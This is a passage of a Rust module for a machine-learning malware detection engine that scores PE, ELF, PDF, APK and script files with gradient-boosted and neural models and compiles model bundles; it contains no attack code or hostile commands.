//! Pure-Rust static machine-learning zero-day malware detection engine (`scour-ml`).
//!
//! Loads a compact, BLAKE3-verified `.scml` multi-specialist GBDT bundle (`Win32`, `Win64`,
//! `DotNet`, `ELF`, `PDF`, `APK`, plus optional `PE`/`All` fallbacks), extracts bit-faithful
//! EMBER-v3 static features in pure Rust (zero C dependencies), evaluates the matching
//! specialist ensemble in microseconds, and produces calibrated probabilities with exact
//! Saabas feature-group explainability.

pub mod apk_struct;
pub mod authenticode;
pub mod byte_cnn;
pub mod elf_struct;
pub mod features;
pub mod fusion;
pub mod gbdt;
pub mod grayzone;
pub mod micro_emu;
pub mod mlp;
pub mod oblivious;
pub mod ordlookup;
pub mod pdf_struct;
pub mod pe;
pub mod script_feat;

use crate::filetype::Kind;
use crate::url::extract::Policy;
use anyhow::{bail, Context, Result};
pub use gbdt::{EvalOutput, FeatureGroup, GbdtModel, GodEval, GodSidecar, MlBundle, ModelKind};
pub use mlp::TabularMlp;
pub use oblivious::ObliviousForest;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, RwLock};
use std::time::{Instant, SystemTime};

/// Built-in 7th specialist: pure-Rust Scour-Script v3 tri-family ensemble (447-tree
/// GBDT+ExtraTrees+Focal + 240-tree CatBoost oblivious forest + Int8 residual MLP;
/// 284.3 KiB, 128-dim, Apache-2.0, trained on 16,574 real PowerShell, Bash, Python,
/// JS, PHP, reverse-shell & supply-chain scripts + adversarial comment-stuffed clones;
/// ROC-AUC 0.99875, 99.38% adversarial stuffed recall, 0/621 held-out Ubuntu `/usr/bin` FP).
static EMBEDDED_SCRIPT_SCML: &[u8] = include_bytes!("script_model.scml");

/// Built-in 4th neural architecture family: pure-Rust `MalConv-Nano` v1.1 Int8 Multi-Scale
/// Gated 1D Byte-CNN (71.3 KiB, 68,745 Int8 params, zero crates, AVX2 + SSE4.1 SIMD,
/// trained with QAT on 28,958 real PE & ELF binaries from `binary-30k` + `DikeDataset` +
/// Alpine/Debian Go/Rust/musl/glibc ELFs; held-out `binary-30k` test ROC-AUC 0.99764
/// [ELF 0.99968, 0/841 FP; PE 0.99680], `DikeDataset` PE test ROC-AUC 0.99712, and
/// 0/1,464 FP on strictly held-out Ubuntu `/usr/bin` + `/usr/sbin` system ELFs).
static EMBEDDED_BYTE_CNN_SCNN: &[u8] = include_bytes!("malconv_nano.scnn");

/// Lazily parsed embedded `MalConv-Nano` Byte-CNN specialist (available offline everywhere).
pub fn embedded_byte_cnn() -> Option<&'static byte_cnn::ByteCnnModel> {
    static CNN_CACHE: OnceLock<Option<byte_cnn::ByteCnnModel>> = OnceLock::new();
    CNN_CACHE
        .get_or_init(|| byte_cnn::ByteCnnModel::from_bytes(EMBEDDED_BYTE_CNN_SCNN).ok())
        .as_ref()
}

/// Evaluate raw PE/ELF binary bytes offline with the embedded 71.3 KiB `MalConv-Nano` Byte-CNN.
pub fn evaluate_embedded_byte_cnn(data: &[u8]) -> Option<MlReport> {
    if data.len() < MIN_ML_BYTES || data.len() > MAX_ML_BYTES {
        return None;
    }
    let is_pe_or_elf = data.starts_with(b"\x7fELF") || (data.len() >= 64 && data.starts_with(b"MZ"));
    if !is_pe_or_elf {
        return None;
    }
    let cnn = embedded_byte_cnn()?;
    let rep = cnn.evaluate(data);
    let mut top_signals = Vec::with_capacity(3);
    for (i, &name) in byte_cnn::REGION_NAMES.iter().enumerate() {
        top_signals.push((name, rep.region_scores[i]));
    }
    top_signals.sort_by(|a, b| b.1.total_cmp(&a.1));
    Some(MlReport {
        model: ModelKind::ByteCnn,
        score: rep.score,
        logit: rep.logit,
        threshold_report: rep.threshold_report,
        threshold_alert: rep.threshold_alert,
        suspicious: rep.suspicious,
        malicious: rep.malicious,
        indicator: "ML.ZeroDay.ByteCNN".to_string(),
        top_signals,
        grayzone_signals: if rep.malicious { vec!["malconv_nano_byte_cnn"] } else { Vec::new() },
        disagreement: 0.0,
        ood_escalated: false,
        byte_cnn_score: Some(rep.score),
        byte_cnn_region: Some(rep.top_region),
        object_path: None,
        elapsed_us: rep.elapsed_us,
    })
}

/// Lazily parsed embedded Script specialist bundle (available offline even without `ml.scml`).
pub fn embedded_script_bundle() -> Option<&'static MlBundle> {
    static BUNDLE_CACHE: OnceLock<Option<MlBundle>> = OnceLock::new();
    BUNDLE_CACHE
        .get_or_init(|| MlBundle::from_bytes(EMBEDDED_SCRIPT_SCML).ok())
        .as_ref()
}

/// Lazily parsed embedded Script specialist model (available offline even without `ml.scml`).
pub fn embedded_script_model() -> Option<&'static GbdtModel> {
    embedded_script_bundle().and_then(|b| b.get(ModelKind::Script))
}

/// Evaluate raw bytes using only the built-in embedded Script specialist (useful when `ml.scml`
/// is not yet downloaded).
pub fn evaluate_embedded_script(data: &[u8]) -> Option<MlReport> {
    if data.len() > MAX_ML_BYTES || !script_feat::looks_like_script(data) {
        return None;
    }
    let model = embedded_script_model()?;
    let t0 = Instant::now();
    let feats = script_feat::extract_script_features_dim(data, model.feature_dim as usize);
    Some(build_report(model, &feats, data, t0))
}

/// Files smaller than this cannot carry meaningful binary/document structure for ML scoring.
const MIN_ML_BYTES: usize = 256;
/// Skip ML feature extraction on giant blobs (e.g. ISOs/media) to preserve scan latency budgets.
const MAX_ML_BYTES: usize = 32 << 20;

/// Parse ML policy (`off | report | alert`).
pub fn parse_policy(s: &str) -> Result<Policy> {
    Ok(match s.trim().to_ascii_lowercase().as_str() {
        "off" => Policy::Off,
        "report" => Policy::Report,
        "alert" => Policy::Alert,
        other => bail!("ML policy {other:?}: use off, report or alert"),
    })
}

/// Result of scoring one scanned file (or unpacked inner object) with the ML engine.
#[derive(Clone, Debug)]
pub struct MlReport {
    pub model: ModelKind,
    pub score: f32,
    pub logit: f32,
    pub threshold_report: f32,
    pub threshold_alert: f32,
    pub suspicious: bool,
    pub malicious: bool,
    pub indicator: String,
    /// Top positively contributing feature groups `(group_name, logit_delta)` from Saabas attribution.
    pub top_signals: Vec<(&'static str, f32)>,
    /// Stage-2 gray-zone deep anomaly signals (non-empty only when Stage-2 ran on an ambiguous file).
    pub grayzone_signals: Vec<&'static str>,
    /// Cross-family / cross-view logit standard deviation (OOD / evasion indicator in Scour-ML v3).
    pub disagreement: f32,
    /// True when high ensemble disagreement automatically escalated the file to Stage-2 / sandbox review.
    pub ood_escalated: bool,
    /// Optional 4th-family `MalConv-Nano` Int8 Byte-CNN raw-byte probability (when Stage-2 or standalone ran).
    pub byte_cnn_score: Option<f32>,
    /// Most influential raw-byte region (`header`, `entry_code`, or `tail_overlay`) from `MalConv-Nano`.
    pub byte_cnn_region: Option<&'static str>,
    /// Optional inner object path when detected via Recursive Unpack-Then-Score ("X-Ray Vision").
    pub object_path: Option<String>,
    pub elapsed_us: u64,
}

impl MlReport {
    /// Format `"ml"` JSON object matching `scour`'s hand-rolled JSON style.
    pub fn json(&self) -> String {
        let q = crate::http::json_escape;
        let mut sigs = String::from("[");
        for (i, (name, delta)) in self.top_signals.iter().enumerate() {
            if i > 0 {
                sigs.push(',');
            }
            sigs.push_str(&format!("{{\"group\":{},\"contribution\":{delta:.3}}}", q(name)));
        }
        sigs.push(']');
        let gz_field = if self.grayzone_signals.is_empty() {
            String::new()
        } else {
            let arr = self.grayzone_signals.iter().map(|s| q(s)).collect::<Vec<_>>().join(",");
            format!(",\"grayzone_signals\":[{arr}]")
        };
        let ood_field = if self.disagreement > 0.0 || self.ood_escalated {
            format!(",\"disagreement\":{:.3},\"ood_escalated\":{}", self.disagreement, self.ood_escalated)
        } else {
            String::new()
        };
        let cnn_field = match (self.byte_cnn_score, self.byte_cnn_region) {
            (Some(s), Some(reg)) => format!(",\"byte_cnn_score\":{s:.4},\"byte_cnn_region\":{}", q(reg)),
            (Some(s), None) => format!(",\"byte_cnn_score\":{s:.4}"),
            _ => String::new(),
        };
        let obj_field = match &self.object_path {
            Some(p) => format!(",\"object_path\":{}", q(p)),
            None => String::new(),
        };
        format!(
            "{{\"model\":{},\"score\":{:.4},\"threshold_report\":{:.3},\"threshold_alert\":{:.3},\"suspicious\":{},\"malicious\":{},\"indicator\":{},\"elapsed_us\":{},\"top_signals\":{sigs}{gz_field}{ood_field}{cnn_field}{obj_field}}}",
            q(self.model.name()),
            self.score,
            self.threshold_report,
            self.threshold_alert,
            self.suspicious,
            self.malicious,
            q(&self.indicator),
            self.elapsed_us,
        )
    }

    /// Short human-readable explanation of top signals (e.g. `"pe_imports +3.4, pe_sections +1.9"`).
    pub fn signals_summary(&self) -> String {
        self.top_signals
            .iter()
            .map(|(g, d)| format!("{g} +{d:.2}"))
            .collect::<Vec<_>>()
            .join(", ")
    }
}

/// Format one `ml-score --json` output line.
pub fn format_score_json(path: &str, rep: Option<&MlReport>) -> String {
    let q = crate::http::json_escape;
    match rep {
        Some(r) => format!("{{\"path\":{},\"ml\":{}}}", q(path), r.json()),
        None => format!("{{\"path\":{},\"ml\":null}}", q(path)),
    }
}

/// Loaded `.scml` bundle with a monotonic `load_id` for result-cache invalidation.
pub struct LoadedMlDb {
    pub load_id: u64,
    pub bundle: MlBundle,
}

static NEXT_ML_LOAD_ID: AtomicU64 = AtomicU64::new(1);

impl LoadedMlDb {
    pub fn load(path: &Path) -> Result<Arc<Self>> {
        let bundle = MlBundle::load_file(path)?;
        Ok(Arc::new(Self {
            load_id: NEXT_ML_LOAD_ID.fetch_add(1, Ordering::Relaxed),
            bundle,
        }))
    }

    pub fn from_bytes(bytes: &[u8]) -> Result<Arc<Self>> {
        let bundle = MlBundle::from_bytes(bytes)?;
        Ok(Arc::new(Self {
            load_id: NEXT_ML_LOAD_ID.fetch_add(1, Ordering::Relaxed),
            bundle,
        }))
    }
}

/// Hot-reloadable ML bundle slot for `scour serve` (mirrors `SimDbSlot` / `UrlDbSlot`).
pub struct MlDbSlot {
    path: Option<PathBuf>,
    state: RwLock<(Option<Arc<LoadedMlDb>>, Option<SystemTime>)>,
}

impl MlDbSlot {
    pub fn open(path: Option<PathBuf>) -> Result<Self> {
        let (db, mtime) = match &path {
            Some(p) if p.exists() => {
                let mt = std::fs::metadata(p).ok().and_then(|m| m.modified().ok());
                (Some(LoadedMlDb::load(p)?), mt)
            }
            Some(p) => bail!("ML model bundle {} does not exist", p.display()),
            None => (None, None),
        };
        Ok(Self {
            path,
            state: RwLock::new((db, mtime)),
        })
    }

    /// Open optional bundle if present on disk; returns empty slot if missing.
    pub fn open_optional(path: Option<PathBuf>) -> Self {
        let (db, mtime) = match &path {
            Some(p) if p.exists() => match LoadedMlDb::load(p) {
                Ok(d) => (Some(d), std::fs::metadata(p).ok().and_then(|m| m.modified().ok())),
                Err(e) => {
                    eprintln!("scour: warning: failed to load ML bundle {}: {e:#}", p.display());
                    (None, None)
                }
            },
            _ => (None, None),
        };
        Self {
            path,
            state: RwLock::new((db, mtime)),
        }
    }

    pub fn current(&self) -> Option<Arc<LoadedMlDb>> {
        self.state.read().unwrap().0.clone()
    }

    pub fn describe(&self) -> String {
        match self.current() {
            Some(d) => format!("{} ({})", d.bundle.summary(), d.bundle.metadata),
            None => "not loaded".to_string(),
        }
    }

    pub fn health_json(&self) -> String {
        let q = crate::http::json_escape;
        let has_embedded_script = embedded_script_model().is_some();
        let has_embedded_byte_cnn = embedded_byte_cnn().is_some();
        match self.current() {
            Some(d) => {
                let mut names: Vec<&str> = d.bundle.models.iter().map(|m| m.kind.name()).collect();
                if has_embedded_script && !names.contains(&"script") {
                    names.push("script");
                }
                if has_embedded_byte_cnn && !names.contains(&"byte_cnn") {
                    names.push("byte_cnn");
                }
                let models = names.iter().map(|n| q(n)).collect::<Vec<_>>().join(",");
                format!(
                    "{{\"loaded\":true,\"models\":[{models}],\"embedded_script\":{has_embedded_script},\"embedded_byte_cnn\":{has_embedded_byte_cnn},\"metadata\":{},\"blake3\":{}}}",
                    q(&d.bundle.metadata),
                    q(&crate::cvd::hex(&d.bundle.blake3)[..16]),
                )
            }
            None => {
                let mut names = Vec::new();
                if has_embedded_script {
                    names.push("\"script\"");
                }
                if has_embedded_byte_cnn {
                    names.push("\"byte_cnn\"");
                }
                let models = names.join(",");
                format!(
                    "{{\"loaded\":false,\"models\":[{models}],\"embedded_script\":{has_embedded_script},\"embedded_byte_cnn\":{has_embedded_byte_cnn}}}"
                )
            }
        }
    }

    pub fn reload(&self, force: bool) -> Result<bool> {
        let Some(path) = &self.path else {
            return Ok(false);
        };
        if !path.exists() {
            return Ok(false);
        }
        let mt = std::fs::metadata(path).ok().and_then(|m| m.modified().ok());
        if !force {
            let g = self.state.read().unwrap();
            if g.1.is_some() && g.1 == mt {
                return Ok(false);
            }
        }
        let loaded = LoadedMlDb::load(path)?;
        let mut g = self.state.write().unwrap();
        *g = (Some(loaded), mt);
        Ok(true)
    }
}

/// Fast heuristic check for Android APK ZIP packages without decompressing entries.
#[inline]
pub fn looks_like_apk(data: &[u8]) -> bool {
    if data.len() < 64 || !data.starts_with(b"PK\x03\x04") {
        return false;
    }
    let head = &data[..data.len().min(65536)];
    let tail = if data.len() > 65536 {
        &data[data.len() - 65536..]
    } else {
        &[]
    };
    let has_manifest = memchr::memmem::find(head, b"AndroidManifest.xml").is_some()
        || memchr::memmem::find(tail, b"AndroidManifest.xml").is_some();
    if has_manifest {
        return true;
    }
    let has_dex = memchr::memmem::find(head, b"classes.dex").is_some()
        || memchr::memmem::find(tail, b"classes.dex").is_some();
    has_dex
}

/// Route raw file bytes to the best available specialist model in `bundle` and evaluate it.
/// Returns `None` for unsupported file types or files outside `[MIN_ML_BYTES, MAX_ML_BYTES]`.
pub fn evaluate_file(bundle: &MlBundle, data: &[u8], kind_hint: Option<Kind>) -> Option<MlReport> {
    if data.len() > MAX_ML_BYTES {
        return None;
    }
    let t0 = Instant::now();

    // 1. PE files (Win32 / Win64 / DotNet)
    if data.len() >= MIN_ML_BYTES {
        let is_pe = matches!(kind_hint, Some(Kind::Pe)) || (data.len() >= 64 && data.starts_with(b"MZ"));
        if is_pe
            && let Some(sub_kind) = pe::classify_pe(data)
        {
            let model = bundle
                .get(sub_kind)
                .or_else(|| bundle.get(ModelKind::PeFallback))
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let (mut feats, _) = pe::extract_pe_features(data);
            if model.feature_dim as usize >= features::FULL_PE_V2_DIM {
                features::append_v2_pe_derived(&mut feats);
            }
            return Some(build_report(model, &feats, data, t0));
        }

        // 2. Linux/Unix ELF executables and shared objects
        let is_elf = matches!(kind_hint, Some(Kind::Elf)) || data.starts_with(b"\x7fELF");
        if is_elf {
            let model = bundle
                .get(ModelKind::Elf)
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let feats = if model.feature_dim as usize >= features::GENERIC_V2_DIM {
                features::extract_generic_v2(data)
            } else {
                features::extract_generic(data)
            };
            return Some(build_report(model, &feats, data, t0));
        }

        // 3. PDF documents (+ optional Scour-ML v3 PdfStruct object-graph co-specialist fusion)
        let is_pdf = matches!(kind_hint, Some(Kind::Pdf))
            || memchr::memmem::find(&data[..data.len().min(1024)], b"%PDF-").is_some();
        if is_pdf {
            let model = bundle
                .get(ModelKind::Pdf)
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let feats = if model.feature_dim as usize >= features::GENERIC_V2_DIM {
                features::extract_generic_v2(data)
            } else {
                features::extract_generic(data)
            };
            let mut rep = build_report(model, &feats, data, t0);
            if let Some(ps_model) = bundle.get(ModelKind::PdfStruct) {
                let sfeats = pdf_struct::extract_pdf_struct_features(data);
                let s_eval = ps_model.evaluate_god(&sfeats, f64::NEG_INFINITY, true);
                fuse_struct_cospecialist(&mut rep, s_eval.logit, 0.25, "pdf_struct_graph", t0);
            }
            return Some(rep);
        }

        // 4. Android APK packages (+ optional Scour-ML v3 ApkStruct MH-100K manifest co-specialist fusion)
        if looks_like_apk(data) {
            let model = bundle
                .get(ModelKind::Apk)
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let feats = if model.feature_dim as usize >= features::GENERIC_V2_DIM {
                features::extract_generic_v2(data)
            } else {
                features::extract_generic(data)
            };
            let mut rep = build_report(model, &feats, data, t0);
            if let Some(as_model) = bundle.get(ModelKind::ApkStruct)
                && let Some(sfeats) = apk_struct::extract_apk_struct_features(data)
            {
                let s_eval = as_model.evaluate_god(&sfeats, f64::NEG_INFINITY, true);
                fuse_struct_cospecialist(&mut rep, s_eval.logit, 0.12, "apk_manifest_perms", t0);
            }
            return Some(rep);
        }
    }

    // 5. Scripts & supply-chain payloads (Bash, Python, JS, PowerShell, PHP, VBA, HTML <script>)
    // Uses bundle's Script specialist if present, otherwise falls back to built-in embedded specialist.
    if script_feat::looks_like_script(data) {
        let model: Option<&GbdtModel> = match bundle.get(ModelKind::Script) {
            Some(m) => Some(m),
            None => embedded_script_model(),
        };
        if let Some(model) = model {
            let feats = script_feat::extract_script_features_dim(data, model.feature_dim as usize);
            return Some(build_report(model, &feats, data, t0));
        }
    }

    None
}

/// Fuse a format-native structural co-specialist (`PdfStruct` / `ApkStruct`) into the main report.
fn fuse_struct_cospecialist(
    rep: &mut MlReport,
    struct_logit: f64,
    weight_struct: f64,
    signal_tag: &'static str,
    t0: Instant,
) {
    let main_logit = rep.logit as f64;
    let fused_logit = (1.0 - weight_struct) * main_logit + weight_struct * struct_logit;
    if main_logit > -0.5 || struct_logit > -0.5 {
        let diff = (main_logit.clamp(-4.0, 4.0) - struct_logit.clamp(-4.0, 4.0)).abs() as f32;
        if diff * 0.5 > rep.disagreement {
            rep.disagreement = diff * 0.5;
        }
    }
    let struct_prob = gbdt::sigmoid(struct_logit);
    if struct_prob >= 0.80 && !rep.grayzone_signals.contains(&signal_tag) {
        rep.grayzone_signals.push(signal_tag);
    }
    rep.logit = fused_logit as f32;
    rep.score = gbdt::sigmoid(fused_logit);
    rep.suspicious = rep.score >= rep.threshold_report;
    rep.malicious = rep.score >= rep.threshold_alert;
    rep.elapsed_us = t0.elapsed().as_micros() as u64;
}

/// Safe early-exit threshold logit (`sigmoid(-0.8473) ≈ 0.30`, safely below Stage-2 gray-zone
/// `0.35` and every specialist's `threshold_report >= 0.55`).
const PRUNE_BELOW_LOGIT: f64 = -0.84729786;
/// Cross-family / cross-view disagreement threshold (`sigma >= 2.0` logits) triggering OOD escalation.
const OOD_DISAGREEMENT_THR: f32 = 2.0;

fn exact_ml_mode() -> bool {
    static EXACT: OnceLock<bool> = OnceLock::new();
    *EXACT.get_or_init(|| std::env::var_os("SCOUR_ML_EXACT").is_some())
}

fn build_report(model: &GbdtModel, feats: &[f32], raw_data: &[u8], t0: Instant) -> MlReport {
    let exact = exact_ml_mode();
    let prune_bound = if model.kind != ModelKind::Script && !exact {
        PRUNE_BELOW_LOGIT
    } else {
        f64::NEG_INFINITY
    };
    let god = model.evaluate_god(feats, prune_bound, exact);
    let mut score = god.score;
    let mut top_signals = Vec::new();
    let mut grayzone_signals = Vec::new();
    let mut byte_cnn_score = None;
    let mut byte_cnn_region = None;
    let mut disagreement = god.disagreement;
    let ood_escalated = disagreement >= OOD_DISAGREEMENT_THR;

    if score >= 0.35 || score >= model.threshold_report || ood_escalated {
        let eval = model.evaluate_explained(feats);
        // Preserve fused God-Mode score if a tri-family sidecar produced it; otherwise use exact eval.score.
        if model.sidecar.is_none() {
            score = eval.score;
        }
        top_signals = eval.top_positive_groups(4);

        if ood_escalated {
            grayzone_signals.push("ml_ood_view_disagreement");
        }
        // Stage-2 Gray-Zone Deep Anomaly Analysis on ambiguous OR high-disagreement OOD files
        if model.kind != ModelKind::Script
            && ((score >= 0.35 && score < model.threshold_alert) || ood_escalated)
        {
            let gz = grayzone::analyze_grayzone(raw_data);
            if gz.score_delta != 0.0 {
                score = (score + gz.score_delta).clamp(0.0, 0.9999);
                grayzone_signals.extend(gz.signals);
            }
            // Quad-family 4th neural specialist: MalConv-Nano Int8 Byte-CNN on ambiguous/OOD PE & ELF
            if matches!(
                model.kind,
                ModelKind::Elf | ModelKind::Win32 | ModelKind::Win64 | ModelKind::DotNet | ModelKind::PeFallback
            ) && let Some(cnn) = embedded_byte_cnn()
            {
                let crep = cnn.evaluate(raw_data);
                byte_cnn_score = Some(crep.score);
                byte_cnn_region = Some(crep.top_region);
                let c_diff = ((crep.logit as f64).clamp(-4.0, 4.0) - god.logit.clamp(-4.0, 4.0)).abs() as f32 * 0.5;
                if c_diff > disagreement {
                    disagreement = c_diff;
                }
                if crep.malicious && score >= 0.35 {
                    score = (score + 0.12).clamp(0.0, 0.9999);
                    grayzone_signals.push("malconv_nano_byte_cnn");
                }
            }
            // Benchmark-A winner: sub-millisecond pure-Rust x86_64 micro-emulation on OOD executables
            if ood_escalated && matches!(model.kind, ModelKind::Elf | ModelKind::Win32 | ModelKind::Win64) {
                let code_off = byte_cnn::find_entry_offset(raw_data).unwrap_or_else(|| {
                    if raw_data.len() > 0x1000 && raw_data.starts_with(b"\x7fELF") { 0x1000 } else { 0 }
                });
                let emu = micro_emu::emulate_x86_64(&raw_data[code_off..raw_data.len().min(code_off + 32768)], 25_000);
                if !emu.suspicious_iocs.is_empty() {
                    score = (score + 0.18).clamp(0.0, 0.9999);
                    grayzone_signals.push("micro_emu_unpacked_iocs");
                }
            }
        }
    }

    let suspicious = score >= model.threshold_report;
    let malicious = score >= model.threshold_alert;
    let indicator = format!("ML.ZeroDay.{}", model.kind.indicator_family());
    MlReport {
        model: model.kind,
        score,
        logit: god.logit as f32,
        threshold_report: model.threshold_report,
        threshold_alert: model.threshold_alert,
        suspicious,
        malicious,
        indicator,
        top_signals,
        grayzone_signals,
        disagreement,
        ood_escalated,
        byte_cnn_score,
        byte_cnn_region,
        object_path: None,
        elapsed_us: t0.elapsed().as_micros() as u64,
    }
}

/// Apply ML alert policy to a scan's `matches` vector (mirrors `sim::apply_alerts`).
pub fn apply_alerts(rep: &MlReport, policy: Policy, matches: &mut Vec<String>, all_match: bool) {
    if policy == Policy::Alert && rep.malicious && (all_match || matches.is_empty()) {
        if !matches.iter().any(|m| m == &rep.indicator) {
            matches.push(rep.indicator.clone());
        }
    }
}

/// Specification for one specialist passed to `scour ml-compile`: `KIND=PATH[:REPORT[:ALERT]]`.
#[derive(Clone, Debug)]
pub struct CompileSpec {
    pub kind: ModelKind,
    pub path: PathBuf,
    pub threshold_report: f32,
    pub threshold_alert: f32,
}

impl CompileSpec {
    pub fn parse(spec: &str) -> Result<Self> {
        let Some((k_str, rest)) = spec.split_once('=') else {
            bail!("bad --model spec {spec:?}: expected KIND=PATH[:REPORT_THR[:ALERT_THR]]");
        };
        let kind = ModelKind::parse(k_str)?;
        // Parse optional trailing `:REPORT[:ALERT]` without breaking Windows drive letters (`C:\...`).
        let parts: Vec<&str> = rest.rsplitn(3, ':').collect();
        let (path_str, report_thr, alert_thr) = match parts.as_slice() {
            [a, r, p] if a.parse::<f32>().is_ok() && r.parse::<f32>().is_ok() => {
                (*p, r.parse::<f32>().unwrap(), a.parse::<f32>().unwrap())
            }
            [r, p] if r.parse::<f32>().is_ok() => {
                let rv = r.parse::<f32>().unwrap();
                (*p, rv, rv.max(0.90))
            }
            _ => (rest, default_report_threshold(kind), default_alert_threshold(kind)),
        };
        Ok(Self {
            kind,
            path: PathBuf::from(path_str),
            threshold_report: report_thr,
            threshold_alert: alert_thr,
        })
    }
}

pub fn default_report_threshold(kind: ModelKind) -> f32 {
    match kind {
        ModelKind::Win32 => 0.77,
        ModelKind::Win64 => 0.85,
        ModelKind::DotNet => 0.90,
        ModelKind::Elf => 0.90,
        ModelKind::Pdf | ModelKind::PdfStruct => 0.55,
        ModelKind::Apk | ModelKind::ApkStruct => 0.90,
        ModelKind::Script => 0.81,
        ModelKind::ByteCnn => 0.70,
        ModelKind::PeFallback => 0.75,
        ModelKind::AllFallback => 0.85,
    }
}

pub fn default_alert_threshold(kind: ModelKind) -> f32 {
    match kind {
        ModelKind::Win32 => 0.943,
        ModelKind::Win64 => 0.990,
        ModelKind::DotNet => 0.995,
        ModelKind::Elf => 0.995,
        ModelKind::Pdf | ModelKind::PdfStruct => 0.900,
        ModelKind::Apk | ModelKind::ApkStruct => 0.990,
        ModelKind::Script => 0.920,
        ModelKind::ByteCnn => 0.995,
        ModelKind::PeFallback => 0.950,
        ModelKind::AllFallback => 0.985,
    }
}

/// Compile a Scour-ML v3 God-Mode INI manifest into a BLAKE3-verified `.scml` v2 bundle.
///
/// Manifest format:
/// ```ini
/// meta = scour-ml v3.0.0 ...
///
/// [specialist]
/// kind = elf
/// lgbm = path1.model@0.35 + path2.model@0.35 + path3.model@0.30
/// stage1_gate = gate.model
/// stage1_gate_logit = -5.5
/// oblivious = cb.scob
/// mlp = net.smlp
/// weights = 1.0, 0.35, 0.15, -0.05
/// thresholds = 0.85, 0.992
/// ```
pub fn compile_v3_manifest(manifest_path: &Path, out_path: &Path) -> Result<usize> {
    let text = std::fs::read_to_string(manifest_path)
        .with_context(|| format!("reading v3 manifest {}", manifest_path.display()))?;
    let base_dir = manifest_path.parent().unwrap_or_else(|| Path::new("."));

    #[derive(Default)]
    struct RawSpec {
        kind: Option<ModelKind>,
        lgbm: Vec<(PathBuf, f32)>,
        stage1_gate: Option<PathBuf>,
        stage1_gate_logit: f32,
        oblivious: Option<PathBuf>,
        mlp: Option<PathBuf>,
        w_gbdt: f32,
        w_cb: f32,
        w_mlp: f32,
        bias: f32,
        thr_rep: Option<f32>,
        thr_alt: Option<f32>,
    }

    let resolve = |raw: &str| -> PathBuf {
        let p = PathBuf::from(raw.trim());
        if p.is_absolute() { p } else { base_dir.join(p) }
    };

    let mut meta = "scour-ml v3 (Apache-2.0)".to_string();
    let mut specs: Vec<RawSpec> = Vec::new();
    let mut cur: Option<RawSpec> = None;

    for raw_line in text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line == "[specialist]" {
            if let Some(prev) = cur.take() {
                specs.push(prev);
            }
            cur = Some(RawSpec {
                stage1_gate_logit: -6.0,
                w_gbdt: 1.0,
                ..Default::default()
            });
            continue;
        }
        let Some((k, v)) = line.split_once('=') else {
            bail!("invalid v3 manifest line: {line:?}");
        };
        let (k, v) = (k.trim(), v.trim());
        if cur.is_none() {
            if k == "meta" {
                meta = v.to_string();
            }
            continue;
        }
        let s = cur.as_mut().unwrap();
        match k {
            "kind" => s.kind = Some(ModelKind::parse(v)?),
            "lgbm" => {
                for item in v.split('+').map(str::trim).filter(|x| !x.is_empty()) {
                    if let Some((p, w)) = item.rsplit_once('@') {
                        let wf = w.trim().parse::<f32>().with_context(|| format!("bad lgbm weight in {item:?}"))?;
                        s.lgbm.push((resolve(p), wf));
                    } else {
                        s.lgbm.push((resolve(item), 1.0));
                    }
                }
            }
            "stage1_gate" => s.stage1_gate = Some(resolve(v)),
            "stage1_gate_logit" => s.stage1_gate_logit = v.parse().context("stage1_gate_logit")?,
            "oblivious" => s.oblivious = Some(resolve(v)),
            "mlp" => s.mlp = Some(resolve(v)),
            "weights" => {
                let parts: Vec<f32> = v
                    .split(',')
                    .map(|x| x.trim().parse::<f32>())
                    .collect::<std::result::Result<_, _>>()
                    .context("parsing weights = w_gbdt,w_cb,w_mlp,bias")?;
                if parts.len() != 4 {
                    bail!("weights expects 4 floats: w_gbdt, w_cb, w_mlp, bias");
                }
                s.w_gbdt = parts[0];
                s.w_cb = parts[1];
                s.w_mlp = parts[2];
                s.bias = parts[3];
            }
            "thresholds" => {
                let parts: Vec<f32> = v
                    .split(',')
                    .map(|x| x.trim().parse::<f32>())
                    .collect::<std::result::Result<_, _>>()
                    .context("parsing thresholds = report,alert")?;
                if parts.len() != 2 {
                    bail!("thresholds expects 2 floats: report, alert");
                }
                s.thr_rep = Some(parts[0]);
                s.thr_alt = Some(parts[1]);
            }
            other => bail!("unknown v3 manifest key {other:?}"),
        }
    }
    if let Some(prev) = cur.take() {
        specs.push(prev);
    }
    if specs.is_empty() {
        bail!("v3 manifest contained no [specialist] sections");
    }

    let mut models = Vec::with_capacity(specs.len());
    for sp in specs {
        let kind = sp.kind.context("missing kind in [specialist]")?;
        if sp.lgbm.is_empty() {
            bail!("missing lgbm models for specialist {}", kind.name());
        }
        let thr_rep = sp.thr_rep.unwrap_or_else(|| default_report_threshold(kind));
        let thr_alt = sp.thr_alt.unwrap_or_else(|| default_alert_threshold(kind));

        let mut comps = Vec::with_capacity(sp.lgbm.len());
        for (path, w) in &sp.lgbm {
            let txt = std::fs::read_to_string(path)
                .with_context(|| format!("reading LightGBM model {}", path.display()))?;
            let m = GbdtModel::from_lgbm_text(&txt, kind, thr_rep, thr_alt)
                .with_context(|| format!("parsing LightGBM model {}", path.display()))?;
            comps.push((m, *w));
        }
        let (mut merged, view_spans) = GbdtModel::merge_weighted(comps)?;

        let has_sidecar = sp.stage1_gate.is_some()
            || sp.oblivious.is_some()
            || sp.mlp.is_some()
            || sp.bias != 0.0
            || (sp.w_gbdt - 1.0).abs() > 1e-6;
        if has_sidecar {
            let stage1_gate = match sp.stage1_gate {
                Some(p) => {
                    let txt = std::fs::read_to_string(&p)
                        .with_context(|| format!("reading stage1_gate {}", p.display()))?;
                    Some(Box::new(GbdtModel::from_lgbm_text(&txt, kind, thr_rep, thr_alt)?))
                }
                None => None,
            };
            let oblivious = match sp.oblivious {
                Some(p) => Some(ObliviousForest::load_scob_file(&p)?),
                None => None,
            };
            let mlp = match sp.mlp {
                Some(p) => Some(TabularMlp::load_smlp_file(&p)?),
                None => None,
            };
            merged.sidecar = Some(Box::new(GodSidecar {
                stage1_gate,
                stage1_gate_logit: sp.stage1_gate_logit,
                oblivious,
                weight_oblivious: sp.w_cb,
                mlp,
                weight_mlp: sp.w_mlp,
                weight_gbdt: sp.w_gbdt,
                meta_bias: sp.bias,
                view_spans,
